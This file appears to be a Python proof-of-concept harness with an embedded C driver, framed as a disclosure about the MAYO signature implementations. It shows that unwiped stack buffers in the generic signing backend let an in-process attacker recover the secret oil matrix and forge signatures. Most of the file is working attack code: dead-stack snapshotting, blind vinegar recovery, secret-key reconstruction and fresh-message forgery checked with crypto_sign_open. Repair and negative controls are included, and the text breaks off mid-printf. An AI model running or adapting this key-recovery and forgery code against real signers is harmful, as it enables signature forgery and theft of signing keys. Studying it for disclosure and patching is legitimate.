#!/usr/bin/env python3
"""MAYO-13: Generic signing backend leaves vinegar-determining P1^T V^T and
(P1 + P1^T) V^T products unwiped on the dead stack, enabling blind dead-stack
secret oil-matrix O recovery and fresh-message forgery through compact
crypto_sign (full-rank-dependent minima: 1 signature on MAYO-1; 3 on MAYO-2)
given an in-process stack-disclosure primitive; this is not black-box EUF-CMA.

Verifies:
  1. Pinned MAYO-spec.pdf SHA-256 and pdftotext anchors (Algorithm 7 on physical
     p. 15 and Chapter 3 C implementation overview on physical p. 21), plus
     5-tree SHA-256 pins of src/generic/generic_arithmetic.h, src/arithmetic.h,
     src/mayo.c, src/CMakeLists.txt, and per-tree .cmake/target.cmake across all
     five submitted C trees (Reference_Implementation, Optimized_Implementation,
     and Additional_Implementations/{AVX2,GFNI,NEON}).
  2. Source-level checks confirming zero mayo_secure_clear calls in
     src/generic/generic_arithmetic.h (unwiped Pv at line 262 in
     compute_M_and_VPV and unwiped Pv, Pt at lines 297-298 in
     compute_M_and_VPV_implicit; plus unwiped temp in compute_rhs at
     src/mayo.c:62 and y, x in sign_signature_internal at src/mayo.c:417,421),
     contrasting with src/arithmetic.h:309-311 where MAYO_HAVE_MULTAB_SIGN
     vector backends wipe VKtmp, O_multabs, and V_multabs.
  3. Live pthread 0xA5-prefilled dead-stack residue census on unmodified
     Reference_Implementation and Optimized_Implementation (MAYO_1 and MAYO_2,
     compact-key crypto_sign and layout-dependent expanded-key
     mayo_sign_signature_esk), plus 1,000-vector random negative controls and
     non-vacuous 0xA5 prefill-only controls. All five trees are source-pinned;
     additional-tree generic ref/opt builds and MAYO_3/5 recovery are not run.
  4. Live blind dead-stack secret oil-matrix O recovery and fresh-message
     forgery through compact crypto_sign on unmodified Reference_Implementation
     and Optimized_Implementation (sk, esk, and saved seed wiped before recovery;
     the recovery routine receives only public pk, msg, sm, and dead-stack bytes).
     Ground-truth O/V buffers remain in the same process for post-hoc scoring,
     so this is not a separate-process attacker demonstration:
       - MAYO_1: 1 crypto_sign call -> blind 2-row GF(16) parity-check scan
         recovers all 10/10 vinegar vectors (800/800 nibbles) -> solves O*X = W
         to recover 100% of O (640/640 nibbles) -> forges a fresh signature via
         mayo_sign_esk accepted by unmodified crypto_sign_open (rc == 0).
       - MAYO_2: 3 crypto_sign calls (3 * 5 = 15 >= o = 13) -> blind 2-row
         GF(16) parity-check scan recovers 5/5 vinegar vectors per call ->
         recovers 100% of O (949/949 nibbles) -> forges a fresh signature
         accepted by unmodified crypto_sign_open (rc == 0).
  5. Clean vector-backend and causal repair controls:
       - Additional_Implementations/AVX2 (MAYO_1, when host CPU supports AVX2):
         0 targeted generic-residue witnesses and 0 blind recovery hits; this
         optional control is reported as SKIP, not PASS, when AVX2 is unavailable.
       - Hand-written local analogues of the wipes in upstream PQCMayo/MAYO-C
         commit ddd28a41fdf3a203eb317b5f3889f5f5b4d3dd67 across Reference and
         Optimized MAYO_1/2: 0 targeted residue witnesses, 0 blind recovery hits,
         and identical public keys, every compact signature, and the ESK signature.
         The script does not apply or authenticate an upstream merge diff.

Exit status: 0 PASS or PASS_WITH_SKIP (optional AVX2 control unavailable),
1 FAIL, 77 SKIP (missing gcc, POSIX pthread stack support, or pdftotext).
"""

from __future__ import annotations

import sys

sys.dont_write_bytecode = True

import argparse
from concurrent.futures import ThreadPoolExecutor
import hashlib
import json
import platform
import shutil
import subprocess
import tempfile
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
SPEC_PDF = HERE / "MAYO-spec.pdf"
PKG = HERE / "submission/MAYO"
REF_TREE = PKG / "Reference_Implementation"
OPT_TREE = PKG / "Optimized_Implementation"
AVX2_TREE = PKG / "Additional_Implementations/AVX2"

CANDIDATE = "MAYO-13"

PINNED_SPEC_SHA256 = (
    "1fc7561dc8ffdbe36c101b985266e4d3c8aa88fa580e18ead215a80ac7bb371f"
)

PINNED_C_FILES_ALL5 = {
    "src/generic/generic_arithmetic.h": (
        "2ffc349c2acd4d6e79b08c2479b01372a870cdd7d86c93124b4d55f281c88d86"
    ),
    "src/arithmetic.h": (
        "a2e83b3ac3f271bd00766c43a2a9f4c723035cf19a77c348ffa511226b4ab135"
    ),
    "src/mayo.c": (
        "d57c77dff3bafad3e063e000544eedb4390197e56762cb8b10d5758cede54645"
    ),
    "src/CMakeLists.txt": (
        "6abd7ac5be3f95e54f9096c91d5678dcc1744eddcf3e7bc5ad3edcf1ea77f441"
    ),
}

PINNED_TARGET_CMAKE = {
    "Reference_Implementation": (
        "e4616092977cfb0e5cbd68579708e31fb0df988b188f4a2057d18d691aee4ed3"
    ),
    "Optimized_Implementation": (
        "4ba53ae7770bea9e18ed9590e3d1ffb3cf3c6a2f663188b67674dd5dbaa3ada4"
    ),
    "Additional_Implementations/AVX2": (
        "c33ac821630c3b4e321efaa096806c5620bdaa802c06f57a76f34ce7e6131db5"
    ),
    "Additional_Implementations/GFNI": (
        "8e3c6e237e39d792613fc03a201360be5b26fb5248507472fb6e11faf2f1725b"
    ),
    "Additional_Implementations/NEON": (
        "3a2366565e175a15d9b6e4920f6c7f7d2c531b929d4e4a8462722393a8a65518"
    ),
}

C_TREES = tuple(PINNED_TARGET_CMAKE.keys())

WITNESS_DRIVER_C = r"""
#define _GNU_SOURCE
#include <pthread.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include <aes_ctr.h>
#include <api.h>
#include <fips202.h>
#include <mayo.h>
#include <mem.h>

#ifdef ENABLE_PARAMS_DYNAMIC
#if MDES_SET == 1
#define MP (&MAYO_1)
#else
#define MP (&MAYO_2)
#endif
#else
#define MP 0
#endif

#if MDES_SET == 1
enum { N = 88, M = 80, O_ = 8, K = 10, SALT = 24, DIG = 32, SKS = 24, NSIGS_NEEDED = 1 };
#elif MDES_SET == 2
enum { N = 86, M = 64, O_ = 13, K = 5, SALT = 24, DIG = 32, SKS = 24, NSIGS_NEEDED = 3 };
#else
#error "MDES_SET must be 1 or 2"
#endif

enum {
    V = N - O_,
    VB = (V + 1) / 2,
    RB = (K * O_ + 1) / 2,
    OB = (V * O_ + 1) / 2,
    MB = M / 2,
    MVL = M / 16,
    P1E = V * (V + 1) / 2,
    P2E = V * O_,
    SIGB = (N * K + 1) / 2 + SALT
};

#define STACK_BYTES (4u << 20)

static int rng_tag = 0;
int randombytes(unsigned char *x, size_t n) {
    for (size_t i = 0; i < n; i++) {
        x[i] = (unsigned char)(rng_tag * 131 + i * 29 + 7);
    }
    return 0;
}

static unsigned char gmul(unsigned char a, unsigned char b) {
    unsigned r = 0;
    for (int i = 0; i < 4; i++) {
        if ((b >> i) & 1) r ^= (unsigned)a << i;
    }
    for (int i = 6; i >= 4; i--) {
        if ((r >> i) & 1) r ^= 0x13u << (i - 4);
    }
    return (unsigned char)r;
}

static unsigned char ginv(unsigned char a) {
    if (a == 0) return 0;
    unsigned char a2 = gmul(a, a), a4 = gmul(a2, a2), a8 = gmul(a4, a4);
    return gmul(gmul(a2, a4), a8); /* a^14 in GF(16) */
}

static void nib(const unsigned char *in, unsigned char *out, int n) {
    for (int i = 0; i < n; i++) out[i] = (in[i / 2] >> (4 * (i & 1))) & 15;
}

static void mvec_axpy(unsigned char *acc, const unsigned char *x, unsigned char a) {
    if (a) {
        for (int t = 0; t < M; t++) acc[t] ^= gmul(a, x[t]);
    }
}

static void packm(const unsigned char *x, unsigned char *b) {
    for (int i = 0; i < MB; i++) b[i] = x[2 * i] | (x[2 * i + 1] << 4);
}

static int p1idx(int r, int c) {
    return r * V - r * (r - 1) / 2 + (c - r);
}

static void hex16_digest(const unsigned char *buf, size_t len, char out_hex[33]) {
    unsigned char d[16];
    shake256(d, sizeof d, buf, len);
    for (int i = 0; i < 16; i++) sprintf(out_hex + 2 * i, "%02x", d[i]);
    out_hex[32] = '\0';
}

static void hex32_digest(const unsigned char *buf, size_t len, char out_hex[65]) {
    unsigned char d[32];
    shake256(d, sizeof d, buf, len);
    for (int i = 0; i < 32; i++) sprintf(out_hex + 2 * i, "%02x", d[i]);
    out_hex[64] = '\0';
}

/* Public lambda derivation matching src/mayo.c:267-299 */
static void derive_public_lambda_nib(const unsigned char *msg, size_t mlen,
                                     const unsigned char *salt,
                                     unsigned char lam_nib[N][M]) {
    unsigned char tmp[DIG + SALT], tenc[MB + 32];
    shake256(tmp, DIG, msg, mlen);
    memcpy(tmp + DIG, salt, SALT);
    shake256(tenc, MB + 32, tmp, DIG + SALT);
    const unsigned char *seed = tenc + MB;
    const unsigned char *iv = seed + 16;
    const size_t nbytes = (size_t)N * (size_t)MB;
    unsigned char ks[N * MB];
    unsigned char in[16 * 64], out[16 * 64];
    uint32_t ctr = 0;
    for (size_t done = 0; done < nbytes; ) {
        size_t nb = (nbytes - done + 15) / 16;
        if (nb > 64) nb = 64;
        for (size_t b = 0; b < nb; b++, ctr++) {
            memcpy(in + 16 * b, iv, 16);
            in[16 * b + 12] ^= (unsigned char)(ctr >> 24);
            in[16 * b + 13] ^= (unsigned char)(ctr >> 16);
            in[16 * b + 14] ^= (unsigned char)(ctr >> 8);
            in[16 * b + 15] ^= (unsigned char)ctr;
        }
        AES_128_ECB(out, in, nb, seed);
        size_t take = (nbytes - done < nb * 16) ? (nbytes - done) : nb * 16;
        memcpy(ks + done, out, take);
        done += take;
    }
    for (int r = 0; r < N; r++) nib(ks + (size_t)r * MB, lam_nib[r], M);
}

typedef struct {
    int use_esk;
    const unsigned char *sk;
    const sk_t *esk;
    const unsigned char *msg;
    size_t mlen;
    unsigned char *out;
    size_t outlen;
    int rc;
} sign_job_t;

static void *sign_worker(void *arg) {
    sign_job_t *job = (sign_job_t *)arg;
    if (job->use_esk) {
        job->rc = mayo_sign_signature_esk(MP, job->out, &job->outlen,
                                          job->msg, job->mlen, job->esk);
    } else {
        job->rc = crypto_sign(job->out, &job->outlen, job->msg, job->mlen, job->sk);
    }
    return NULL;
}

static int find_successful_attempt_vinegars(
        const unsigned char *seed_sk, const unsigned char Onib[V][O_],
        const unsigned char *msg, size_t mlen, const unsigned char *sig,
        unsigned char vv_out[K][V]) {
    unsigned char tmp[DIG + SALT + SKS + 1], Vb[K * VB + RB], s[N * K];
    shake256(tmp, DIG, msg, mlen);
    memcpy(tmp + DIG, sig + SIGB - SALT, SALT);
    memcpy(tmp + DIG + SALT, seed_sk, SKS);
    nib(sig, s, N * K);
    for (int c = 0; c < 256; c++) {
        tmp[DIG + SALT + SKS] = (unsigned char)c;
        shake256(Vb, sizeof Vb, tmp, sizeof tmp);
        int ok = 1;
        for (int i = 0; i < K && ok; i++) {
            nib(Vb + i * VB, vv_out[i], V);
            for (int r = 0; r < V && ok; r++) {
                unsigned char acc = vv_out[i][r];
                for (int q = 0; q < O_; q++) {
                    acc ^= gmul(Onib[r][q], s[i * N + V + q]);
                }
                ok = (acc == s[i * N + r]);
            }
        }
        if (ok) return c;
    }
    return -1;
}

/* Precomputed 2-row GF(16) solver: [M_r1; M_r2] * v = [u1; u2] (2M x V) */
typedef struct {
    int rank;
    int ncheck;
    unsigned char pinv[V][2 * M];
    unsigned char hchk[2 * M][2 * M];
} two_row_solver_t;

static int build_two_row_solver(const unsigned char P1n[P1E][M], int r1, int r2,
                                int is_pt, two_row_solver_t *sol) {
    enum { R2 = 2 * M };
    unsigned char aug[R2][V + R2];
    memset(aug, 0, sizeof aug);
    for (int which = 0; which < 2; which++) {
        int row_idx = (which == 0) ? r1 : r2;
        int base = which * M;
        for (int col = 0; col < V; col++) {
            if (!is_pt) {
                if (col == row_idx) continue;
                int e = (row_idx < col) ? p1idx(row_idx, col) : p1idx(col, row_idx);
                for (int t = 0; t < M; t++) aug[base + t][col] = P1n[e][t];
            } else {
                if (col > row_idx) continue;
                int e = p1idx(col, row_idx);
                for (int t = 0; t < M; t++) aug[base + t][col] = P1n[e][t];
            }
        }
    }
    for (int i = 0; i < R2; i++) aug[i][V + i] = 1;

    int piv_row = 0;
    for (int col = 0; col < V && piv_row < R2; col++) {
        int sel = -1;
        for (int r = piv_row; r < R2; r++) {
            if (aug[r][col] != 0) { sel = r; break; }
        }
        if (sel < 0) continue;
        if (sel != piv_row) {
            for (int c = 0; c < V + R2; c++) {
                unsigned char t = aug[piv_row][c];
                aug[piv_row][c] = aug[sel][c];
                aug[sel][c] = t;
            }
        }
        unsigned char inv = ginv(aug[piv_row][col]);
        for (int c = col; c < V + R2; c++) aug[piv_row][c] = gmul(aug[piv_row][c], inv);
        for (int r = 0; r < R2; r++) {
            if (r != piv_row && aug[r][col] != 0) {
                unsigned char f = aug[r][col];
                for (int c = col; c < V + R2; c++) aug[r][c] ^= gmul(f, aug[piv_row][c]);
            }
        }
        piv_row++;
    }
    sol->rank = piv_row;
    if (piv_row != V) return -1;
    sol->ncheck = R2 - V;
    for (int i = 0; i < V; i++) memcpy(sol->pinv[i], &aug[i][V], R2);
    for (int i = 0; i < sol->ncheck; i++) memcpy(sol->hchk[i], &aug[V + i][V], R2);
    return 0;
}

static int check_and_solve_v(const two_row_solver_t *sol,
                             const unsigned char u[2 * M],
                             int fast_only, unsigned char v_out[V]) {
    int lim = fast_only ? 4 : sol->ncheck;
    for (int i = 0; i < lim; i++) {
        unsigned char acc = 0;
        const unsigned char *h = sol->hchk[i];
        for (int c = 0; c < 2 * M; c++) {
            if (h[c] && u[c]) acc ^= gmul(h[c], u[c]);
        }
        if (acc != 0) return 0;
    }
    if (!fast_only && v_out) {
        int nonzero = 0;
        for (int i = 0; i < V; i++) {
            unsigned char acc = 0;
            const unsigned char *p = sol->pinv[i];
            for (int c = 0; c < 2 * M; c++) {
                if (p[c] && u[c]) acc ^= gmul(p[c], u[c]);
            }
            v_out[i] = acc;
            nonzero |= acc;
        }
        /* Zero-filled wiped regions otherwise solve as a degenerate zero vector. */
        if (!nonzero) return 0;
    }
    return 1;
}

/* Strictly blind vinegar recovery: uses ONLY public P1n, msg, sig, and dead stack */
static int blind_recover_vinegars(const unsigned char P1n[P1E][M],
                                  const unsigned char *msg, size_t mlen,
                                  const unsigned char *sig,
                                  const uint8_t *dead, size_t dead_len,
                                  unsigned char v_rec[K][V],
                                  const char **which_array) {
    unsigned char lam_nib[N][M];
    derive_public_lambda_nib(msg, mlen, sig + SIGB - SALT, lam_nib);

    const struct { int is_pt; int r1; int r2; const char *label; } probes[3] = {
        { 0, V - 2, V - 1, "Pv" },
        { 0, V / 2, V / 2 + 1, "Pv" },
        { 1, V - 2, V - 1, "Pt" }
    };

    size_t stride_row = (size_t)K * MB;
    if (dead_len < 2 * stride_row) return -1;

    for (int pr = 0; pr < 3; pr++) {
        two_row_solver_t sol;
        if (build_two_row_solver(P1n, probes[pr].r1, probes[pr].r2,
                                 probes[pr].is_pt, &sol) != 0) {
            continue;
        }
        for (size_t off = MB; off + stride_row + (K - 1) * MB <= dead_len; off += 8) {
            const uint8_t *p1 = dead + off;
            unsigned char u[2 * M];
            nib(p1, u, M);
            nib(dead + off + stride_row, u + M, M);
            if (!check_and_solve_v(&sol, u, 1, NULL)) continue;
            if (!check_and_solve_v(&sol, u, 0, v_rec[1])) continue;

            size_t row_base = off - MB;
            int all_j_ok = 1;
            for (int j = 0; j < K; j++) {
                if (j == 1) continue;
                nib(dead + row_base + (size_t)j * MB, u, M);
                nib(dead + row_base + stride_row + (size_t)j * MB, u + M, M);
                if (!probes[pr].is_pt && j == 0) {
                    for (int t = 0; t < M; t++) {
                        u[t] ^= lam_nib[probes[pr].r1][t];
                        u[M + t] ^= lam_nib[probes[pr].r2][t];
                    }
                }
                if (!check_and_solve_v(&sol, u, 0, v_rec[j])) {
                    all_j_ok = 0;
                    break;
                }
            }
            if (all_j_ok) {
                *which_array = probes[pr].label;
                return 0;
            }
        }
    }
    return -1;
}

int main(void) {
    static unsigned char pk[4096], sk[4096];
    static sk_t esk;
    rng_tag = 1;
    if (crypto_sign_keypair(pk, sk) != 0) return 2;
    if (mayo_expand_sk(MP, sk, &esk) != 0) return 2;

    char pk_hex[33], sm0_hex[33], esk_sig_hex[33], all_outputs_hex[65];
    hex16_digest(pk, CRYPTO_PUBLICKEYBYTES, pk_hex);

    /* Ground truth stays live for post-hoc scoring; it is not an attacker input. */
    unsigned char seed_sk_gt[SKS];
    memcpy(seed_sk_gt, sk, SKS);
    unsigned char S_gt[16 + OB], on_gt[V * O_], O_true[V][O_];
    shake256(S_gt, sizeof S_gt, seed_sk_gt, SKS);
    nib(S_gt + 16, on_gt, V * O_);
    for (int r = 0; r < V; r++) {
        for (int c = 0; c < O_; c++) O_true[r][c] = on_gt[r * O_ + c];
    }
    mayo_secure_clear(S_gt, sizeof S_gt);
    mayo_secure_clear(on_gt, sizeof on_gt);

    void *stk = NULL;
    if (posix_memalign(&stk, 4096, STACK_BYTES) != 0) return 2;

    /* Negative control: prefill-only stack before any signing call */
    memset(stk, 0xA5, STACK_BYTES);
    static unsigned char P_pub[(P1E + P2E) * MB];
    static unsigned char P1n_pub[P1E][M];
    AES_128_CTR(P_pub, sizeof P_pub, pk, 16);
    for (int e = 0; e < P1E; e++) nib(P_pub + (size_t)e * MB, P1n_pub[e], M);

    /* 1. Run NSIGS_NEEDED compact-key crypto_sign calls on 0xA5-prefilled worker stack */
    static unsigned char msgs[NSIGS_NEEDED][33];
    static unsigned char sms[NSIGS_NEEDED][4096];
    static size_t smlens[NSIGS_NEEDED];
    static uint8_t *dead_snaps[NSIGS_NEEDED];
    static size_t dead_lens[NSIGS_NEEDED];
    static unsigned char V_true_all[NSIGS_NEEDED][K][V];

    int prefill_blind_hits = 0;
    {
        unsigned char dummy_msg[33] = {0}, dummy_sig[SIGB] = {0}, dummy_v[K][V];
        const char *dummy_src = "none";
        if (blind_recover_vinegars(P1n_pub, dummy_msg, sizeof dummy_msg, dummy_sig,
                                   (const uint8_t *)stk, 65536, dummy_v, &dummy_src) == 0) {
            prefill_blind_hits = 1;
        }
    }

    for (int q = 0; q < NSIGS_NEEDED; q++) {
        memset(msgs[q], (unsigned char)(0x33 + q), sizeof msgs[q]);
        memset(stk, 0xA5, STACK_BYTES);
        sign_job_t job = { 0, sk, NULL, msgs[q], sizeof msgs[q], sms[q], 0, -1 };
        pthread_attr_t attr;
        pthread_attr_init(&attr);
        pthread_attr_setstack(&attr, stk, STACK_BYTES);
        rng_tag = 2 + q;
        pthread_t th;
        pthread_create(&th, &attr, sign_worker, &job);
        pthread_join(th, NULL);
        pthread_attr_destroy(&attr);
        if (job.rc != 0) return 3;
        smlens[q] = job.outlen;

        uint8_t *bytes = (uint8_t *)stk;
        size_t low = 0;
        while (low < STACK_BYTES && bytes[low] == 0xA5) low++;
        dead_lens[q] = STACK_BYTES - low;
        dead_snaps[q] = malloc(dead_lens[q]);
        if (!dead_snaps[q]) return 3;
        memcpy(dead_snaps[q], bytes + low, dead_lens[q]);

        if (find_successful_attempt_vinegars(seed_sk_gt, O_true, msgs[q], sizeof msgs[q],
                                             sms[q], V_true_all[q]) < 0) {
            return 3;
        }
    }
    hex16_digest(sms[0], smlens[0], sm0_hex);

    /* 2. Run 1 ESK mayo_sign_signature_esk call on fresh 0xA5-prefilled worker stack */
    unsigned char esk_sig[4096];
    size_t esk_siglen = 0;
    memset(stk, 0xA5, STACK_BYTES);
    {
        sign_job_t job = { 1, NULL, &esk, msgs[0], sizeof msgs[0], esk_sig, 0, -1 };
        pthread_attr_t attr;
        pthread_attr_init(&attr);
        pthread_attr_setstack(&attr, stk, STACK_BYTES);
        rng_tag = 2;
        pthread_t th;
        pthread_create(&th, &attr, sign_worker, &job);
        pthread_join(th, NULL);
        pthread_attr_destroy(&attr);
        if (job.rc != 0) return 4;
        esk_siglen = job.outlen;
    }
    hex16_digest(esk_sig, esk_siglen, esk_sig_hex);

    /* Cover the public key, every compact signature, and the ESK signature. */
    size_t all_outputs_len = CRYPTO_PUBLICKEYBYTES + sizeof(uint64_t) + esk_siglen;
    for (int q = 0; q < NSIGS_NEEDED; q++) all_outputs_len += sizeof(uint64_t) + smlens[q];
    unsigned char *all_outputs = malloc(all_outputs_len);
    if (!all_outputs) return 4;
    size_t all_off = 0;
    memcpy(all_outputs + all_off, pk, CRYPTO_PUBLICKEYBYTES);
    all_off += CRYPTO_PUBLICKEYBYTES;
    for (int q = 0; q < NSIGS_NEEDED; q++) {
        uint64_t len = smlens[q];
        memcpy(all_outputs + all_off, &len, sizeof len);
        all_off += sizeof len;
        memcpy(all_outputs + all_off, sms[q], smlens[q]);
        all_off += smlens[q];
    }
    uint64_t esk_len = esk_siglen;
    memcpy(all_outputs + all_off, &esk_len, sizeof esk_len);
    all_off += sizeof esk_len;
    memcpy(all_outputs + all_off, esk_sig, esk_siglen);
    all_off += esk_siglen;
    if (all_off != all_outputs_len) return 4;
    hex32_digest(all_outputs, all_outputs_len, all_outputs_hex);
    free(all_outputs);

    long esk_p1vt_found = 0, esk_p1vt_total = 0;
    int esk_full_rows = 0;
    size_t esk_dead_bytes = 0;
    {
        uint8_t *bytes = (uint8_t *)stk;
        size_t low = 0;
        while (low < STACK_BYTES && bytes[low] == 0xA5) low++;
        const uint8_t *hay = bytes + low;
        size_t hn = STACK_BYTES - low;
        esk_dead_bytes = hn;
        unsigned char vv_esk[K][V], acc[M], b[MB];
        if (find_successful_attempt_vinegars(seed_sk_gt, O_true, msgs[0], sizeof msgs[0],
                                             esk_sig, vv_esk) < 0) {
            return 4;
        }
        for (int r = 0; r < V; r++) {
            int row_hits = 0;
            for (int j = 0; j < K; j++) {
                memset(acc, 0, M);
                for (int c = r; c < V; c++) mvec_axpy(acc, P1n_pub[p1idx(r, c)], vv_esk[j][c]);
                packm(acc, b);
                int z = 1;
                for (int i = 0; i < MB; i++) z &= (b[i] == 0);
                if (!z) {
                    esk_p1vt_total++;
                    if (memmem(hay, hn, b, MB)) {
                        esk_p1vt_found++;
                        row_hits++;
                    }
                }
            }
            if (row_hits == K) esk_full_rows++;
        }
    }
    free(stk);

    /* 3. Verbatim residue census on compact-key call q=0 */
    long pt_found = 0, pt_total = 0;
    long pv_found = 0, pv_total = 0;
    long pv0_found = 0, pv0_total = 0;
    int pt_min_col = V, pv_min_col = V;
    long rand_ctl_found = 0;
    {
        const uint8_t *hay = dead_snaps[0];
        size_t hn = dead_lens[0];
        unsigned char lam0[N][M], acc[M], b[MB];
        derive_public_lambda_nib(msgs[0], sizeof msgs[0], sms[0] + SIGB - SALT, lam0);

        for (int j = 0; j < K; j++) {
            int ptc = 0, pvc = 0;
            for (int c = 0; c < V; c++) {
                memset(acc, 0, M);
                for (int r = 0; r <= c; r++) {
                    mvec_axpy(acc, P1n_pub[p1idx(r, c)], V_true_all[0][j][r]);
                }
                packm(acc, b);
                int z = 1;
                for (int i = 0; i < MB; i++) z &= (b[i] == 0);
                if (!z) {
                    pt_total++;
                    if (memmem(hay, hn, b, MB)) { pt_found++; ptc++; }
                }
            }
            if (ptc < pt_min_col) pt_min_col = ptc;

            for (int r = 0; r < V; r++) {
                memset(acc, 0, M);
                for (int c = 0; c < V; c++) {
                    if (c != r) {
                        int e = (r < c) ? p1idx(r, c) : p1idx(c, r);
                        mvec_axpy(acc, P1n_pub[e], V_true_all[0][j][c]);
                    }
                }
                if (j == 0) {
                    for (int t = 0; t < M; t++) acc[t] ^= lam0[r][t];
                }
                packm(acc, b);
                int z = 1;
                for (int i = 0; i < MB; i++) z &= (b[i] == 0);
                if (!z) {
                    if (j >= 1) {
                        pv_total++;
                        if (memmem(hay, hn, b, MB)) { pv_found++; pvc++; }
                    } else {
                        pv0_total++;
                        if (memmem(hay, hn, b, MB)) pv0_found++;
                    }
                }
            }
            if (j >= 1 && pvc < pv_min_col) pv_min_col = pvc;
        }

        uint32_t lcg = 0x13579BDFu;
        for (int t = 0; t < 1000; t++) {
            for (int i = 0; i < MB; i++) {
                lcg = lcg * 1664525u + 1013904223u;
                b[i] = (unsigned char)(lcg >> 24);
            }
            if (memmem(hay, hn, b, MB) != NULL) rand_ctl_found++;
        }
    }

    /* 4. WIPE sk, esk, and seed_sk_gt completely before running blind recovery! */
    mayo_secure_clear(sk, sizeof sk);
    mayo_secure_clear(&esk, sizeof esk);
    mayo_secure_clear(seed_sk_gt, sizeof seed_sk_gt);

    /* 5. Strictly blind dead-stack vinegar + secret O recovery + fresh forgery */
    enum { TOTAL_COLS = NSIGS_NEEDED * K };
    unsigned char X_cols[TOTAL_COLS][O_];
    unsigned char W_cols[TOTAL_COLS][V];
    const char *hit_array = "none";
    int blind_vinegars_ok = 1;
    int vinegar_nibbles_matched = 0;

    for (int q = 0; q < NSIGS_NEEDED; q++) {
        unsigned char v_rec[K][V];
        if (blind_recover_vinegars(P1n_pub, msgs[q], sizeof msgs[q], sms[q],
                                   dead_snaps[q], dead_lens[q], v_rec, &hit_array) != 0) {
            blind_vinegars_ok = 0;
            break;
        }
        for (int j = 0; j < K; j++) {
            for (int r = 0; r < V; r++) {
                if (v_rec[j][r] == V_true_all[q][j][r]) vinegar_nibbles_matched++;
            }
        }
        unsigned char s_nib[N * K];
        nib(sms[q], s_nib, N * K);
        for (int j = 0; j < K; j++) {
            int col = q * K + j;
            for (int c = 0; c < O_; c++) X_cols[col][c] = s_nib[j * N + V + c];
            for (int r = 0; r < V; r++) W_cols[col][r] = s_nib[j * N + r] ^ v_rec[j][r];
        }
    }

    int o_rank = 0;
    int o_nibbles_matched = 0;
    int forge_sign_rc = -1;
    int forge_open_rc = -1;
    int forge_msg_match = 0;

    if (blind_vinegars_ok) {
        unsigned char augO[TOTAL_COLS][O_ + V];
        memset(augO, 0, sizeof augO);
        for (int col = 0; col < TOTAL_COLS; col++) {
            for (int c = 0; c < O_; c++) augO[col][c] = X_cols[col][c];
            for (int r = 0; r < V; r++) augO[col][O_ + r] = W_cols[col][r];
        }
        int pr = 0;
        for (int c = 0; c < O_ && pr < TOTAL_COLS; c++) {
            int sel = -1;
            for (int r = pr; r < TOTAL_COLS; r++) {
                if (augO[r][c] != 0) { sel = r; break; }
            }
            if (sel < 0) continue;
            if (sel != pr) {
                for (int k = 0; k < O_ + V; k++) {
                    unsigned char t = augO[pr][k];
                    augO[pr][k] = augO[sel][k];
                    augO[sel][k] = t;
                }
            }
            unsigned char inv = ginv(augO[pr][c]);
            for (int k = c; k < O_ + V; k++) augO[pr][k] = gmul(augO[pr][k], inv);
            for (int r = 0; r < TOTAL_COLS; r++) {
                if (r != pr && augO[r][c] != 0) {
                    unsigned char f = augO[r][c];
                    for (int k = c; k < O_ + V; k++) augO[r][k] ^= gmul(f, augO[pr][k]);
                }
            }
            pr++;
        }
        o_rank = pr;
        if (o_rank == O_) {
            unsigned char O_rec[V][O_];
            for (int c = 0; c < O_; c++) {
                for (int r = 0; r < V; r++) {
                    O_rec[r][c] = augO[c][O_ + r];
                    if (O_rec[r][c] == O_true[r][c]) o_nibbles_matched++;
                }
            }

            /* Construct expanded key solely from public P1, P2 and recovered O_rec */
            static sk_t forged_esk;
            memset(&forged_esk, 0, sizeof forged_esk);
            memset(forged_esk.sk_seed, 0x42, SKS);
            for (int r = 0; r < V; r++) {
                for (int c = 0; c < O_; c++) {
                    forged_esk.O[r * O_ + c] = O_rec[r][c];
                }
            }
            memcpy(forged_esk.p, P_pub, sizeof P_pub);
            unsigned char L_nib[M];
            uint8_t *L_bytes = (uint8_t *)(forged_esk.p + (size_t)P1E * MVL);
            for (int r = 0; r < V; r++) {
                for (int k = 0; k < O_; k++) {
                    nib(L_bytes + (size_t)(r * O_ + k) * MB, L_nib, M);
                    for (int c = 0; c < V; c++) {
                        if (c == r) continue;
                        unsigned char o_ck = O_rec[c][k];
                        if (!o_ck) continue;
                        int e = (r < c) ? p1idx(r, c) : p1idx(c, r);
                        for (int t = 0; t < M; t++) L_nib[t] ^= gmul(o_ck, P1n_pub[e][t]);
                    }
                    packm(L_nib, L_bytes + (size_t)(r * O_ + k) * MB);
                }
            }

            const unsigned char fresh_msg[] = "MAYO-13 blind dead-stack forgery witness";
            unsigned char forged_sm[4096], opened_msg[4096];
            size_t forged_smlen = 0, opened_mlen = 0;
            rng_tag = 99;
            forge_sign_rc = mayo_sign_esk(MP, forged_sm, &forged_smlen,
                                          fresh_msg, sizeof fresh_msg, &forged_esk);
            if (forge_sign_rc == 0) {
                forge_open_rc = crypto_sign_open(opened_msg, &opened_mlen,
                                                 forged_sm, forged_smlen, pk);
                forge_msg_match = (forge_open_rc == 0
                                   && opened_mlen == sizeof fresh_msg
                                   && memcmp(opened_msg, fresh_msg, sizeof fresh_msg) == 0);
            }
            mayo_secure_clear(&forged_esk, sizeof forged_esk);
        }
    }

    for (int q = 0; q < NSIGS_NEEDED; q++) free(dead_snaps[q]);

    printf("{"
           "\"alg\":\"%s\","
           "\"nsigs\":%d,"
           "\"compact_dead_bytes\":%zu,"
           "\"esk_dead_bytes\":%zu,"
           "\"pt_found\":%ld,\"pt_total\":%ld,\"pt_min_col\":%d,"
           "\"pv_found\":%ld,\"pv_total\":%ld,\"pv_min_col\":%d,"
           "\"pv0_found\":%ld,\"pv0_total\":%ld,"
           "\"esk_p1vt_found\":%ld,\"esk_p1vt_total\":%ld,\"esk_full_rows\":%d,"
           "\"rand_ctl_found\":%ld,"
           "\"prefill_blind_hits\":%d,"
           "\"blind_vinegars_ok\":%d,"
           "\"hit_array\":\"%s\","
           "\"vinegar_nibbles_matched\":%d,"
           "\"vinegar_nibbles_total\":%d,"
           "\"o_rank\":%d,"
           "\"o_nibbles_matched\":%d,"
           "\"o_nibbles_total\":%d,"
           "\"forge_sign_rc\":%d,"
           "\"forge_open_rc\":%d,"
           "\"forge_msg_match\":%d,"
           "\"pk_digest16\":\"%s\","
           "\"sm0_digest16\":\"%s\","
           "\"esk_sig_digest16\":\"%s\","
           "\"all_outputs_digest64\":\"%s\""
           "}\n",
